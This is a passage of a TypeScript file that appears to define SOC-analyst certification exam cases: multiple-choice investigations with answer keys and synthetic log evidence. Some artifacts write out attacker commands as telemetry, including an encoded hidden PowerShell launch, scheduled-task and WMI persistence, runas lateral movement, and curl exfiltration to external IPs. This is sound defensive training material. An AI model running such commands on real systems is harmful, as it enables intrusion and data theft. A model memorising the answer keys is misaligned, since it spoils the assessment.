// ============================================================
// BlueTeamDeck SOC Simulator — v156 investigation case banks (level-based exams)
//
// The v156 exam program: every certification is HARD AT ITS LEVEL.
// The tier gates keep their tier (L1/L2/L3); the multi-level courses
// (NET-401 spans L1→L3, CLOUD/DET/CTI span L2→L3) offer a LEVEL
// CHOICE, and the L2/L3 pitches carry a HEAVIER investigation part
// — because the real world is hands-on, not recall.
//
// This file adds the new case sets (all synthetic training data,
// same contract as academy-exam-investigations.ts: scenario +
// labeled evidence artifacts, no grading data inside the caseFile):
//   INV_MEDIUM_PLUS  +5 L2-depth cases for the SOC-201 gate (10→15)
//   INV_HARD_PLUS    +5 L3-depth cases for the SOC-301 gate (10→15)
//   INV_WIRE_L1      10 L1-pitched recognition/escalation cases (NET@L1)
//   INV_WIRE_L2X     +5 L2 wire-investigation cases (NET@L2)
//   INV_WIRE_L3X     +5 L3 deep wire cases (NET@L3)
//   INV_CLOUD_L2X / INV_CLOUD_L3X   (+5 / +5) CLOUD-401 per level
//   INV_DET_L2X   / INV_DET_L3X     (+5 / +5) DET-401 per level
//   INV_CTI_L2X   / INV_CTI_L3X     (+5 / +5) CTI-401 per level
// ============================================================
import type { ExamQuestion } from './academy-types'
import { stableShuffle } from './exam-balance'

/**
 * v156 balance: the hand-authored case sets carry their correct options
 * at a natural index (mostly 1) — the same convergence the exam banks
 * fix with balanceExam. Variant papers mix SMALL pools of these cases
 * with topic-filtered knowledge questions, so the shared-paper spread
 * needs the case sets pre-balanced the same way (deterministic seed =
 * entry id + question text; identical on server and client, stable
 * across restarts). balanceExam on the final paper then re-shuffles
 * the whole key, but pre-balancing the cases keeps intermediate
 * subsets (paper assembly) from inheriting the raw hand bias.
 */
function balanceCaseSet(id: string, cases: ExamQuestion[]): ExamQuestion[] {
  return cases.map((q) => {
    const order = stableShuffle([0, 1, 2, 3], `${id}|${q.q}`)
    return { ...q, options: order.map((i) => q.options[i]), answer: order.indexOf(q.answer) }
  })
}

// ---------------- L2 gate · SOC-201 (+5 investigation-depth cases) ----------------

const INV_MEDIUM_PLUS_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Persistence & Malware',
    q: 'The events below follow a phishing click-through. What is the persistence mechanism, and what must the sweep cover before this host is called clean?',
    options: [
      'A single scheduled task under \\Web\\Update\\OfficeUpdate launched stage2.exe; deleting it and confirming the binary is removed from disk clears persistence.',
      'Dual persistence exists via a scheduled task and a WMI event subscription; sweep tasks, run keys, services, and WMI, then verify no re-execution occurs.',
      'Only a WMI Filter and Consumer pair persists via WmiPrvSE.exe; the scheduled task was a benign decoy and requires no verification after removing the filter.',
      'A Run key and hidden service (7045) likely survive cleanup; disable Office macros, reboot the workstation, and mark persistence eradicated after one scan.',
    ],
    answer: 1,
    explain: 'Two independent mechanisms appear: a masquerading scheduled task (\\Web\\Update\\OfficeUpdate) and a WMI event subscription (filter, consumer, binding) that re-executed stage2.exe at 09:53:44 after task deletion at 09:52:10. A Windows persistence sweep must cover run keys, scheduled tasks, services, and WMI subscriptions, verified by absence of re-execution across a clean interval.',
    caseFile: {
      scenario: 'Mail filter quarantined a loan-review attachment, but the user opened it 4 minutes earlier. You have the endpoint telemetry from click to now.',
      artifacts: [
        {
          label: 'Process + task telemetry, 09:41–09:54 UTC (synthetic training data)',
          kind: 'edr',
          content: [
            '09:41:22  EXCEL.EXE  ←  invoice-2841.xlsm  (macro execution, child spawned)',
            '09:41:24  cmd.exe   ←  powershell -nop -w hidden -enc SQBFAFgA...',
            '09:41:26  stage2.exe  →  %AppData%\\Micro\\Office\\stage2.exe',
            '09:44:02  schtasks.exe /Create /TN "Web\\Update\\OfficeUpdate" /SC MINUTE /MO 30',
            '            /TR "%AppData%\\Micro\\Office\\stage2.exe" /F',
            '09:52:10  (cleanup attempt 1)  task deleted by responder — schtasks /Delete',
            '09:53:44  stage2.exe  re-executed  parent: WmiPrvSE.exe   ← WMI consumer fired',
          ].join('\n'),
        },
        {
          label: 'WMI repository extract (synthetic training data)',
          kind: 'winevent',
          content: [
            'Filter   : SELECT * FROM __InstanceModificationEvent WITHIN 60',
            '           WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\'',
            'Consumer : %AppData%\\Micro\\Office\\stage2.exe  (CommandLineEventConsumer)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Timeline & Scoping',
    q: 'Three log sources tell the story of a compromised web server. Which timeline entry is the defensible FIRST fact of compromise, and why?',
    options: [
      'The 13:12 deploy SSH login from 10.20.4.11, since it is the earliest privileged session recorded on the host before any suspicious web traffic.',
      'The 14:02 EDR quarantine of /tmp/.ice, since endpoint alerts provide the first verified malicious behavior confirmed by automated behavioral logic.',
      'The 13:58 POST to /assets/css.php, since web, auth, and EDR logs corroborate it as the start of code execution; 14:02 and 14:06 are downstream effects.',
      'The 14:06 curl transfer of 412 MB to 185.220.101.34:443, since confirmed outbound data movement defines the earliest actionable start of compromise.',
    ],
    answer: 2,
    explain: 'A defensible first-fact entry requires corroboration and causal position: the 13:58:02 POST to /assets/css.php aligns with the 13:58:03 www-data worker session and 13:58:05 execution of /tmp/.ice. The 13:55:41 upload POST should be inspected as a staging precursor, while the 13:12 deploy login is authorized maintenance under CHG-4812. The 14:02 quarantine and 14:06 egress are downstream effects.',
    caseFile: {
      scenario: 'www-prod-03 serves a pricing portal. EDR quarantined a file at 14:02; you pulled the three records that surround it.',
      artifacts: [
        {
          label: 'Web access log 13:55–14:02 (synthetic training data)',
          kind: 'other',
          content: [
            '13:55:41  203.0.113.24  POST /upload/handler.php     200  412  UA "python-requests/2.31"',
            '13:58:02  203.0.113.24  POST /assets/css.php        200  1289 UA "python-requests/2.31"',
            '14:01:57  198.51.100.7 GET  /assets/css.php         200  12   UA "Mozilla/5.0"',
          ].join('\n'),
        },
        {
          label: 'EDR telemetry (synthetic training data)',
          kind: 'edr',
          content: [
            '13:58:05  php-fpm child  →  /tmp/.ice  execution  (new file, no signer)',
            '14:02:11  EDR quarantine: /tmp/.ice  (behavior: encode + spawn)',
            '14:06:40  www-data  →  curl 185.220.101.34:443  (large payload, 412 MB)',
          ].join('\n'),
        },
        {
          label: 'Auth log excerpt (synthetic training data)',
          kind: 'linux',
          content: [
            '13:12:09  accepted  deploy@www-prod-03  from 10.20.4.11  (sudo: service nginx reload, CHG-4812)',
            '13:58:03  accepted  www-data local  (php-fpm worker session)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Identity Attacks',
    q: 'The domain-controller events below cluster around one service account. What happened, and what is the highest-value next check?',
    options: [
      'AS-REP roasting against non-pre-auth accounts; audit userAccountControl flags for DONT_REQ_PREAUTH and reset krbtgt across the domain immediately.',
      'Golden-ticket forgery abusing cached RC4 service keys; inspect DC-01 for abnormal TGT lifetimes and initiate a double krbtgt password reset first.',
      'Authorized service-health polling from WS-FIN-114; confirm whether svc-sql01 normally queries backup and monitor SPNs before closing the alert.',
      'Kerberoasting of multiple SPN accounts using RC4 tickets; audit RC4 TGS requests by host and rotate long-lived passwords on affected SPN accounts.',
    ],
    answer: 3,
    explain: 'Event 4769 (TGS-REQ) shows one workstation (WS-FIN-114) requesting RC4 (0x17) service tickets for six distinct SPNs in 13 seconds, five of which it never accesses in baseline. That pattern indicates Kerberoasting, not AS-REP roasting (which uses Event 4768 without pre-auth) or TGT forgery. Prioritize password rotation for aged SPN accounts like svc-backup (611 days) and svc-sql01 (402 days); no evidence justifies a krbtgt reset.',
    caseFile: {
      scenario: 'The "KERBEROS-ANOM" correlation rule fired on DC-01: a workstation requested service tickets for an unusual set of accounts in under 30 seconds.',
      artifacts: [
        {
          label: 'DC-01 — 4769 events (TGS requested), 03:14 UTC (synthetic training data)',
          kind: 'winevent',
          content: [
            '03:14:01  svc-sql01    enc=0x17 (RC4)  from WS-FIN-114  TicketOptions=0x40810000',
            '03:14:03  svc-backup   enc=0x17 (RC4)  from WS-FIN-114  TicketOptions=0x40810000',
            '03:14:06  svc-print    enc=0x17 (RC4)  from WS-FIN-114  TicketOptions=0x40810000',
            '03:14:08  svc-intranet enc=0x17 (RC4)  from WS-FIN-114  TicketOptions=0x40810000',
            '03:14:11  svc-report   enc=0x17 (RC4)  from WS-FIN-114  TicketOptions=0x40810000',
            '03:14:14  svc-monitor  enc=0x17 (RC4)  from WS-FIN-114  TicketOptions=0x40810000',
          ].join('\n'),
        },
        {
          label: 'Account context (synthetic training data)',
          kind: 'other',
          content: [
            'svc-backup  last password change: 611 days ago   SPN: backup/intranet.northwind',
            'svc-sql01   last password change: 402 days ago   SPN: MSSQLSvc/sql01:1433',
            'baseline: WS-FIN-114 authenticates to svc-sql01 daily; svc-backup/print/intranet/report/monitor — never',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Lateral Movement',
    q: 'Given the authentication pattern below, which scoping statement is correct, and what evidence gap must be closed first?',
    options: [
      'WS-HQ-217, HQ-FIN-DB, and svc-report reach are in scope; first inspect pre-08:43 activity on WS-HQ-217 to see how the account credential was obtained.',
      'Only HQ-FIN-DB and the finance$ share are in scope; first pull SMB packet captures for 08:46 to confirm file access before touching the workstation.',
      'Only svc-report and HQ-APP-04 are in scope; disable the scheduled job first, then verify whether the 08:44:41 failure blocked unauthorized access.',
      'Scope is limited to user j.mensah until exploitation is proven; first check domain policy for logon-hour exceptions before escalating WS-HQ-217.',
    ],
    answer: 0,
    explain: 'WS-HQ-217 saw an interactive logon (Type 2) for j.mensah at 08:43:11, then ran runas as svc-report at 08:44:02 and authenticated to HQ-FIN-DB and finance$ — a host that never uses svc-report in baseline. Scope must cover the workstation, HQ-FIN-DB, and everywhere svc-report can authenticate. The top upstream gap is WS-HQ-217 activity before 08:43 to establish how j.mensah or the service credential was compromised.',
    caseFile: {
      scenario: 'A revenue-reporting job failed overnight; the service account it uses authenticated from a host it never uses.',
      artifacts: [
        {
          label: 'HQ-FIN-DB — 4624/4625 excerpt (synthetic training data)',
          kind: 'winevent',
          content: [
            '08:44:38  4624  svc-report  LogonType=3  from WS-HQ-217 (10.31.7.217)',
            '08:44:41  4625  svc-report  from WS-HQ-217  status=0xC000006A (bad password retry)',
            '08:44:43  4624  svc-report  LogonType=3  from WS-HQ-217',
            '08:46:02  5140  share \\\\HQ-FIN-DB\\finance$ accessed from WS-HQ-217',
          ].join('\n'),
        },
        {
          label: 'WS-HQ-217 — local logon + process context (synthetic training data)',
          kind: 'edr',
          content: [
            '08:43:11  4624  LogonType=2  (interactive)  nw\\j.mensah  — helpdesk session',
            '08:44:02  4688  cmd.exe  ←  explorer.exe   "runas /user:nw\\svc-report cmd"',
            '08:44:36  4688  cmd.exe (as svc-report)  →  net use \\\\HQ-FIN-DB\\finance$',
          ].join('\n'),
        },
        {
          label: 'Baseline note (synthetic training data)',
          kind: 'other',
          content: 'svc-report authenticates ONLY from HQ-APP-04 (scheduled job, 02:00 daily). WS-HQ-217 has never authenticated as svc-report before this event.',
        },
      ],
    },
  },
  {
    topic: 'Investigation — Response Decisions',
    q: 'Exfil is actively running. Which containment call is correct, and why does the runner-up choice lose?',
    options: [
      'Power off SRV-DATA-02 immediately to sever outbound transfers fastest; RAM contents and archive details can be reconstructed later from firewall logs.',
      'Revoke service account credentials and block only the destination domain in DNS; existing TCP transfers terminate immediately once DNS entries expire.',
      'Keep SRV-DATA-02 online and monitor passively until the transfer completes; full NetFlow volume establishes scope better than early containment.',
      'Network-isolate SRV-DATA-02 while leaving it powered on to halt egress and keep RAM, active handles, and session artifacts intact for forensic capture.',
    ],
    answer: 3,
    explain: 'Network isolation halts the active transfer immediately while preserving volatile evidence in memory (process state, file handles, staged archive details, and network sockets). Powering off destroys RAM and makes determining exact exfiltrated data harder; passive monitoring permits additional data loss; and revoking credentials or changing DNS does not drop an already-established TCP session to 198.51.100.77.',
    caseFile: {
      scenario: 'NetFlow shows SRV-DATA-02 mid-transfer to a fresh domain; the EDR shows the moving process still running.',
      artifacts: [
        {
          label: 'NetFlow export, 17:12–17:16 UTC (synthetic training data)',
          kind: 'netflow',
          content: [
            '17:12:40  SRV-DATA-02 → 198.51.100.77:443  1.2 GB  duration 00:00:58',
            '17:13:41  SRV-DATA-02 → 198.51.100.77:443  1.4 GB  duration 00:01:02',
            '17:14:44  SRV-DATA-02 → 198.51.100.77:443  1.3 GB  duration 00:00:55   ← ACTIVE',
            'whois: 198.51.100.77 → domain registered 11 days ago',
          ].join('\n'),
        },
        {
          label: 'EDR process view (synthetic training data)',
          kind: 'edr',
          content: [
            '17:10:12  rar.exe (signed)  ←  cmd.exe   args: a -hp:… archive staging (finance-share)',
            '17:12:33  curl.exe  ←  cmd.exe   →  198.51.100.77:443  (running, 3rd child)',
            'note: curl spawned from a cmd whose parent is the same chain as rar — one operator session',
          ].join('\n'),
        },
      ],
    },
  },
]

// ---------------- L3 gate · SOC-301 (+5 investigation-depth cases) ----------------

const INV_HARD_PLUS_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Hunt Analysis',
    q: 'The hunt query below returned this anomaly. What does the telemetry actually establish, and what does the hunt NOT prove?',
    options: [
      'It proves confirmed credential theft on all three hosts; 0x1010 LSASS access is conclusive regardless of binary signature and merits immediate P1 reset.',
      'It flags three candidate hosts with 0x1010 LSASS access masks; theft is unproven until process lineage, paths, and loaded modules are validated per host.',
      'It proves only that two unsigned binaries failed against EDR; SecScanHost.exe can be excluded globally and the remaining alerts closed without triage.',
      'It indicates a ransomware precursor event on HR and Sales subnets; skip host validation and immediately isolate all three endpoints for disk reimaging.',
    ],
    answer: 1,
    explain: 'A hunt result identifies candidates for validation, not a verdict. GrantedAccess 0x1010 (PROCESS_QUERY_LIMITED_INFORMATION | PROCESS_VM_READ) matches credential-dumping tooling, yet legitimate security scanners can also open it — as WS-SALES-12 (SecScanHost.exe, signed) may illustrate. Validate process lineage, binary paths, and loaded modules on each host (especially the two unsigned unknown.exe hosts) before assigning severity.',
    caseFile: {
      scenario: 'Enterprise hunt: LSASS memory-access anomalies over 24h. The KQL returned three hosts; you have the raw rows and the hunt context.',
      artifacts: [
        {
          label: 'Hunt result rows (synthetic training data)',
          kind: 'query',
          content: [
            'DeviceName         Process             GrantedAccess  Signature',
            'WS-SALES-07        unknown.exe         0x1010         unsigned',
            'WS-SALES-12        SecScanHost.exe     0x1010         signed (in-house)',
            'SRV-HR-01          unknown.exe         0x1010         unsigned',
            'match rate: 3 hosts of 1,940 queried (0.15%)',
          ].join('\n'),
        },
        {
          label: 'Hunt query (synthetic training data)',
          kind: 'query',
          content: [
            'DeviceEvents',
            '| where Timestamp > ago(24h) and ActionType == "OpenProcessApiCall"',
            '| where FileName =~ "lsass.exe"',
            '| where tostring(parse_json(AdditionalFields).GrantedAccess) == "0x1010"',
            '| project Timestamp, DeviceName, InitiatingProcessFileName, InitiatingProcessCommandLine',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Detection Tuning',
    q: 'A process-creation rule fires 400×/day for four days. What is the correct root-cause read and the right fix?',
    options: [
      'Delete the generic rule and replace it with an allowlist-only policy; 400 daily alerts prove the cmd.exe detection cannot distinguish benign parents.',
      'Apply a rule-wide overnight suppression window on weekdays; this stops backup noise while leaving daytime hrtool.exe monitoring completely intact.',
      'A signed backup agent on one VLAN drives the spike; add a scoped exclusion on path, signer, and host group so hrtool.exe coverage stays intact.',
      'Raise the alert severity and add a 50-event threshold per hour; legitimate backups batch below the threshold while malicious LOLBin abuse stays visible.',
    ],
    answer: 2,
    explain: 'All ~400 daily firings across Mon–Thu come from 11 hosts in backup-VLAN running signed backup.exe ("Cirro Data Systems") invoking vssadmin list writers via cmd.exe. An exclusion scoped to that binary path, signer, and host role preserves detection against hrtool.exe and unauthorized LOLBin abuse. Deleting the rule, suppressing overnight hours, or raising thresholds all introduce unnecessary blind spots.',
    caseFile: {
      scenario: 'Rule "suspicious cmd.exe parent" went from 2/day to 400/day on Monday. You pulled the firing analytics before touching the rule.',
      artifacts: [
        {
          label: 'Rule firing distribution, last 5 days (synthetic training data)',
          kind: 'other',
          content: [
            'day    fires   distinct hosts   top parent → child',
            'Fri     2        2               user-initiated',
            'Mon   412       11 (backup-VLAN)  backup.exe → cmd.exe /c vssadmin list writers',
            'Tue   401       11 (backup-VLAN)  same pattern',
            'Wed   396       11 (backup-VLAN)  same pattern',
            'Thu   399       11 (backup-VLAN)  same pattern',
            'signer: backup.exe → "Cirro Data Systems" (trusted, 9 years)',
          ].join('\n'),
        },
        {
          label: 'Rule source (synthetic training data)',
          kind: 'rule',
          content: [
            'process_creation_win_cmd_susp_parent:',
            '  selection: { ParentImage|endswith: [\'backup.exe\',\'hrtool.exe\'],',
            '               Image|endswith: \'cmd.exe\' }',
            '  condition: selection',
            'history: authored for hrtool.exe → cmd -enc abuse; never scoped by signer or host role',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Query Craft',
    q: 'The hunt query returns zero rows against data that demonstrably exists. What is the bug?',
    options: [
      'A join-key type mismatch compares hex string "0x1a4c" with decimal integer 6732; normalize both sides with matching numeric casts before filtering.',
      'The ActionType filter uses case-insensitive matching against a case-sensitive column; switching =~ to == will return the missing DeviceEvents rows.',
      'The lookback window lacks an explicit Timestamp filter, so KQL defaults to one hour and silently excludes the 02:14 UTC rclone execution records.',
      'The subquery returns an empty list because distinct ProcessId omits string columns; switch distinct to summarize count() to restore the join values.',
    ],
    answer: 0,
    explain: 'Hex 0x1a4c equals decimal 6732, so both tables hold the exact same ProcessId in incompatible formats (string vs integer). The equality check inside `in (suspect)` silently discards every row with no runtime error. Always sample join keys on both sides and normalize casts (e.g., toint()/tolong()) before re-running the query.',
    caseFile: {
      scenario: 'The detection engineer swears the endpoint logged the exact process; the query says otherwise. You have the query and both sides of the data.',
      artifacts: [
        {
          label: 'The hunt query (synthetic training data)',
          kind: 'query',
          content: [
            'let suspect = DeviceProcessEvents',
            '  | where FileName =~ "rclone.exe" | distinct ProcessId;',
            'DeviceEvents',
            '  | where ProcessId in (suspect) and ActionType =~ "ProcessCreated"',
            '// returns 0 rows',
          ].join('\n'),
        },
        {
          label: 'Raw rows, both tables (synthetic training data)',
          kind: 'query',
          content: [
            'DeviceProcessEvents: FileName=rclone.exe  ProcessId="0x1a4c"  Timestamp=02:14 UTC',
            'DeviceEvents:        ActionType=ProcessCreated  ProcessId=6732  Timestamp=02:14 UTC',
            'sanity check: 0x1a4c == 6732',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Coverage Gaps',
    q: 'You have the coverage matrix and the telemetry inventory below. Which detection gap should be closed FIRST, and on what basis?',
    options: [
      'Close T1566 phishing first by doubling rule count from four to eight; email remains the highest-frequency initial access vector across all sectors.',
      'Close T1003 credential dumping first; even though ETW telemetry requires an agent rollout, credential theft carries higher post-access risk than T1055.',
      'Defer both red cells until ETW collection finishes fleet-wide, then ship T1055 and T1003 together so the coverage matrix reflects one unified release.',
      'Close T1055 injection first; it appears in 3 of 4 sector intrusions and Sysmon EID 8 already flows from 1,940 endpoints, needing only detection logic.',
    ],
    answer: 3,
    explain: 'Prioritize gaps by threat prevalence multiplied by implementation readiness. T1055 was observed in 3 of 4 recent sector intrusions and Sysmon EID 8 is already ingested at 99.2% parse rate across 1,940 endpoints, making it a fast content-only win. T1003 is valid but blocked on a multi-week ETW agent change, and T1566 already has four active rules.',
    caseFile: {
      scenario: 'Quarterly coverage review. The matrix shows two red cells; the telemetry inventory and the intel feed disagree about which matters.',
      artifacts: [
        {
          label: 'Coverage matrix excerpt (synthetic training data)',
          kind: 'other',
          content: [
            'technique            rules   last exercised   status',
            'T1566 Phishing       4       12 days ago     covered',
            'T1055 Process Inject 0       never           GAP (red)',
            'T1003 OS Cred Dump   0       never           GAP (red)',
          ].join('\n'),
        },
        {
          label: 'Telemetry inventory + intel context (synthetic training data)',
          kind: 'other',
          content: [
            'Sysmon EID 8 (CreateRemoteThread): collected from all 1,940 endpoints, 99.2% parse rate',
            'ETW process-memory providers: NOT collected (would need agent change + approval)',
            'intel feed: T1055 used in 3 of last 4 sector intrusions; T1003 in 1',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Rule Review',
    q: 'Reviewing a Sigma rule before promotion: the sample events below DID NOT fire it. What is the defect?',
    options: [
      'The logsource lacks a Sysmon EventID filter, causing the Sigma converter to drop process_creation events that omit the default Windows Security header.',
      'The selection matches only "-enc " with a trailing space, missing PowerShell aliases like "-e" and "-encodedcommand"; update it to match all switch forms.',
      'The golden-set events use lowercase powershell.exe and mixed-case -NoP, causing case-sensitive matching to skip both base64 command lines during CI tests.',
      'The condition clause lacks a wildcard quantifier around selection, so rules with a single field only evaluate the first token of each CommandLine string.',
    ],
    answer: 1,
    explain: 'PowerShell accepts unambiguous prefixes of `-EncodedCommand` (such as `-e`, `-en`, `-enc`, and `-encodedcommand`) case-insensitively. Matching only `"-enc "` with a trailing space misses both golden-set events. Expanding the selection to cover abbreviated switch aliases (and validating against the golden set) closes the bypass before promotion.',
    caseFile: {
      scenario: 'Pre-promotion review for a Sigma rule on encoded PowerShell. The CI golden set says two real-capture events failed to match.',
      artifacts: [
        {
          label: 'The Sigma rule (synthetic training data)',
          kind: 'rule',
          content: [
            'title: Suspicious Encoded PowerShell Command Line',
            'detection:',
            '  selection:',
            '    CommandLine|contains: "-enc "',
            '  condition: selection',
            'logsource: product: windows  category: process_creation',
          ].join('\n'),
        },
        {
          label: 'Golden-set events (real-shape, synthetic) that failed to match',
          kind: 'winevent',
          content: [
            'Event 1: powershell.exe -NoP -e JABjAGwA... (base64)',
            'Event 2: powershell.exe -encodedcommand SQBFAFgA... (base64, longer)',
            'expected: both events match the rule\u2019s intent (encoded PowerShell)',
            'result:   neither fired — CommandLine lacks literal "-enc "',
          ].join('\n'),
        },
      ],
    },
  },
]

// ---------------- NET-401 @ L1 — 10 recognition/escalation cases ----------------
// The L1 pitch: read real wire evidence, make the on-shift call — escalate with
// the right priority, or close honestly. No deep analysis required at this level.

const INV_WIRE_L1_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Packet Evidence',
    q: 'The proxy log below shows one workstation\u2019s outbound HTTPS pattern. As the L1 on shift, what is the correct call?',
    options: [
      'Close as routine browsing: encrypted HTTPS CONNECT tunnels to CDN-styled domains occur normally across corporate endpoints.',
      'Escalate as suspected C2 beaconing: exact 60s ±1s intervals and fixed 289-byte CONNECT requests need L2 review, not closure.',
      'Escalate as active ransomware: uniform 289-byte HTTPS requests at 03:00 UTC indicate live file-encryption key exchange.',
      'Block the destination IP directly at the perimeter firewall and close the alert without handing off context to Tier 2.',
    ],
    answer: 1,
    explain: 'Machine-regular cadence is the L1 tell that separates beacon-shaped traffic from browsing: humans are bursty, software is metronomic. The correct L1 action is escalation with the observed facts (cadence, destination, volume) — the correct LEVEL is "suspected C2, needs L2 confirmation," not a claimed compromise. Blocking unilaterally without an L2 path breaks evidence and coordination; and there is no ransomware indicator in this log at all.',
    caseFile: {
      scenario: 'The overnight correlation alert fired on WS-OPS-19: "regular outbound HTTPS". You have the proxy excerpt.',
      artifacts: [
        {
          label: 'Proxy log excerpt, 03:00–03:06 UTC (synthetic training data)',
          kind: 'proxy',
          content: [
            '03:00:12  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
            '03:01:12  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
            '03:02:11  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
            '03:03:12  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
            '03:04:11  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
            '03:05:12  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'The firewall log below shows one internal host failing to reach one external host over and over. What is the right L1 read?',
    options: [
      'Close as routine external noise: blocked outbound attempts to external IP addresses represent normal background traffic.',
      'Close as already mitigated: because firewall policy returned DENY on every attempt, the internal endpoint carries no risk.',
      'Route to network engineering as a routing outage: repeated TCP retries indicate the firewall is dropping legitimate apps.',
      'Escalate as possible orphaned C2: periodic retries to one blocked IP/port warrant L2 host checks despite the DENY action.',
    ],
    answer: 3,
    explain: 'A single destination, tried repeatedly on a timer, from a host whose other traffic is healthy, is the classic "orphaned implant" picture: the malware is running, its C2 is gone, and it retries on schedule. Blocking already happened — the risk is not the outbound packet, it is the infected host making it. "Denied means safe" is the trap: the deny did not clean the host. The L1 call is escalate-with-facts, and the fact set is exactly: who, where, how often.',
    caseFile: {
      scenario: 'You are watching the deny log during a quiet shift. One entry dominates.',
      artifacts: [
        {
          label: 'Firewall deny log, 22:00–22:10 UTC (synthetic training data)',
          kind: 'firewall',
          content: [
            '22:00:41  DENY  TCP  WS-ACCT-04 → 185.199.110.153:8443  (attempt 1)',
            '22:02:41  DENY  TCP  WS-ACCT-04 → 185.199.110.153:8443  (attempt 2)',
            '22:04:41  DENY  TCP  WS-ACCT-04 → 185.199.110.153:8443  (attempt 3)',
            '22:06:41  DENY  TCP  WS-ACCT-04 → 185.199.110.153:8443  (attempt 4)',
            '22:08:41  DENY  TCP  WS-ACCT-04 → 185.199.110.153:8443  (attempt 5)',
            'context: WS-ACCT-04 other internet access — normal volume, normal destinations',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'DNS logs below show thousands of unique subdomains under one parent domain, from one host. What is the correct L1 disposition?',
    options: [
      'Escalate as suspected DGA/DNS tunneling: 2,412 unique hex NXDOMAIN queries under one domain far exceed baseline rates.',
      'Close as CDN traffic: content delivery networks routinely generate thousands of random 6-character NXDOMAIN queries daily.',
      'Escalate as an inbound DNS DDoS attack: elevated NXDOMAIN responses indicate external bots are flooding the DC resolver.',
      'Flush and restart the local DNS client cache service on 10.44.2.31 to halt further queries and close the alert as resolved.',
    ],
    answer: 0,
    explain: 'The volume-and-randomness signature is the point: CDNs reuse stable, meaningful labels; DGA/tunneling generates thousands of random/encoded labels (here returning NXDOMAIN, strongly pointing to DGA or failed tunneling probes). The L1 judgment is recognition of anomalous single-host behavior, recording count/parent/host, and escalating for L2 process and wire correlation. It is outbound from an internal host, not an inbound flood, and restarting cache never removes the generating process.',
    caseFile: {
      scenario: 'The "DNS volume anomaly" dashboard tile turned red at 06:10. You pulled the resolver query log.',
      artifacts: [
        {
          label: 'Resolver query log, 06:04–06:10 UTC (synthetic training data)',
          kind: 'dns',
          content: [
            '06:04:02  10.44.2.31  A?  8f3a91.mm-stats-net.com        NXDOMAIN',
            '06:04:04  10.44.2.31  A?  c17d42.mm-stats-net.com        NXDOMAIN',
            '06:04:06  10.44.2.31  A?  0e9b88.mm-stats-net.com        NXDOMAIN',
            'queries: 2,412 in 6 minutes (normal host: 30–80/hour)',
            'distinct labels: all random hex, 6 chars, single parent domain',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Triage Decisions',
    q: 'The firewall deny log shows an internal host scanning many OTHER internal hosts. What is the correct L1 read and routing?',
    options: [
      'Immediately declare a P1 confirmed breach and initiate full enterprise subnet isolation before verifying scanner assets.',
      'Close automatically as benign trust: east-west probes between RFC 1918 subnets carry negligible lateral-movement exposure.',
      'Verify scanner asset list and change calendar first; escalate as suspected internal recon since no scan is scheduled now.',
      'Shut down the source switchport permanently without pulling logs, scheduling a ticket review for the next business week.',
    ],
    answer: 2,
    explain: 'Internal port-sweep patterns have a dominant benign explanation (the authorized scanner) and a serious malicious one (post-compromise reconnaissance); the L1 discipline is to check the benign explanation first against real records — the scan calendar and the asset list — because that check costs one minute and correctly routes the alert either way. Here no scan is scheduled tonight, so escalate as suspected internal recon (or confirm if scan-vault-01 fired out of window). Trusting "internal = safe" is dangerous, and permanently disabling the port destroys access and evidence.',
    caseFile: {
      scenario: 'The correlation rule "internal sweep" fired on the 10.20.0.0/16 range at 01:20.',
      artifacts: [
        {
          label: 'Firewall deny log, 01:20–01:24 UTC (synthetic training data)',
          kind: 'firewall',
          content: [
            '01:20:11  DENY  10.20.4.9 → 10.20.7.1:445   (host 1 of sweep)',
            '01:20:12  DENY  10.20.4.9 → 10.20.7.2:445',
            '01:20:13  DENY  10.20.4.9 → 10.20.7.3:445',
            'pattern: sequential /16 sweep, ports 445/139/3389, ~1 host/sec',
            'asset list check: 10.20.4.9 = scan-vault-01? calendar: no scan scheduled tonight',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'One host\u2019s NetFlow below shows a 3 GB upload at 03:00 to a file-sync domain nobody in that department uses. What is the correct L1 call?',
    options: [
      'Close as routine nightly backup: multi-gigabyte transfers occurring at 03:00 UTC represent standard endpoint image syncs.',
      'Escalate as suspected exfiltration: 3.1 GB uploaded off-hours to an unapproved SaaS domain violates business-fit baseline.',
      'Close as personal media usage: payroll employees commonly upload several gigabytes of personal backups outside shift hours.',
      'Reclassify as Windows Update traffic: operating-system patching routinely pushes multi-gigabyte outbound HTTPS uploads.',
    ],
    answer: 1,
    explain: 'Volume alone is never the finding — 3 GB overnight is indistinguishable from a backup; what makes the pattern reportable is FIT: a destination with no business relationship to the owner of the data. The L1 craft is capturing that reasoning in the ticket (host, volume, destination, business-fit argument) so L2 inherits a hypothesis, not a hunch. Also note the direction: this is UPLOAD (egress), not the update-download pattern.',
    caseFile: {
      scenario: 'The daily NetFlow digest flagged "top talker" on the finance VLAN.',
      artifacts: [
        {
          label: 'NetFlow digest, finance VLAN (synthetic training data)',
          kind: 'netflow',
          content: [
            '03:02:11  WS-FIN-12 → 162.244.80.2:443  3.1 GB  UP  duration 41 min  domain: filestash.io',
